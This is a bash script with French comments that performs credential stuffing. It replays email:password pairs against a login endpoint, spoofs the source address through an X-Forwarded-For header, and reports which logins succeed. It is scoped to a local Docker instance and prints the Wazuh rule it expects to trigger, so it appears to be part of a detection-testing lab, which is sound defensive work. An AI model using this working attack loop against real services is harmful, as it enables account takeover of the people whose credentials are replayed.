#!/usr/bin/env bash
# Credential stuffing (BONUS) — rôle C
# Rejoue une liste email:password contre POST /login.
# PÉRIMÈTRE : uniquement l'instance Docker locale (http://localhost:3000).
#
# Usage:
#   bash credential-stuffing.sh <creds_file> [base_url] [attacker_ip]
#   bash credential-stuffing.sh creds-sample.txt http://localhost:3000 203.0.113.77
#
# Format du fichier de creds : une ligne "email:password" (lignes vides / # ignorées).

set -u

CREDS_FILE="${1:?Usage: credential-stuffing.sh <creds_file> [base_url] [attacker_ip]}"
BASE_URL="${2:-http://localhost:3000}"
ATTACKER_IP="${3:-203.0.113.77}"

if [ ! -f "$CREDS_FILE" ]; then
  echo "Fichier de creds introuvable : $CREDS_FILE" >&2
  exit 1
fi

echo "Credential stuffing -> $BASE_URL  (X-Forwarded-For: $ATTACKER_IP)"
echo "----------------------------------------------------------------"

total=0; success=0; failure=0

while IFS= read -r line || [ -n "$line" ]; do
  # ignore lignes vides et commentaires
  case "$line" in ''|'#'*) continue ;; esac
  email="${line%%:*}"
  password="${line#*:}"
  total=$((total + 1))

  # -L suit la redirection ; -w imprime l'URL finale pour distinguer succès/échec
  final_url=$(curl -s -o /dev/null -L -w '%{url_effective}' \
    -H "X-Forwarded-For: $ATTACKER_IP" \
    --data-urlencode "email=$email" \
    --data-urlencode "password=$password" \
    "$BASE_URL/login")

  case "$final_url" in
    *"/dashboard"*)   success=$((success + 1)); echo "  [SUCCESS] $email" ;;
    *"error=1"*|*"/login"*) failure=$((failure + 1)); echo "  [fail]    $email" ;;
    *) failure=$((failure + 1)); echo "  [fail?]   $email -> $final_url" ;;
  esac
done < "$CREDS_FILE"

echo "----------------------------------------------------------------"
echo "Total: $total | succès: $success | échecs: $failure"
echo "Signature attendue côté Wazuh : $failure auth_failure sur des users distincts,"
echo "même source_ip ($ATTACKER_IP) -> règle 100102 (T1110.004)."
